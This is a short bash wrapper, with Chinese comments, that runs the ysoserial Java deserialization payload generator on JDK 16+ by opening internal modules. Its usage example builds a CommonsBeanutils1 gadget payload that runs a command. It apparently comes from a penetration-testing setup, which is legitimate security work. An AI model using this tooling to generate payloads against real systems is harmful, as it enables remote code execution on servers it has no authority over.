#!/bin/bash
# ysoserial 在 JDK 16+ 上要 --add-opens 才能访问 TemplatesImpl 内部类（JPMS 封装）
# 用法: ./yso.sh <gadget> "<command>"  例: ./yso.sh CommonsBeanutils1 "touch /tmp/success16"
exec java \
  --add-opens java.base/java.lang=ALL-UNNAMED \
  --add-opens java.base/java.util=ALL-UNNAMED \
  --add-opens java.base/java.net=ALL-UNNAMED \
  --add-opens java.base/sun.nio.ch=ALL-UNNAMED \
  --add-opens java.xml/com.sun.org.apache.xalan.internal.xsltc.trax=ALL-UNNAMED \
  --add-opens java.xml/com.sun.org.apache.xalan.internal.xsltc.runtime=ALL-UNNAMED \
  --add-opens java.base/java.lang.reflect=ALL-UNNAMED \
  -jar "$HOME/pt/D16/ysoserial-all.jar" "$@"
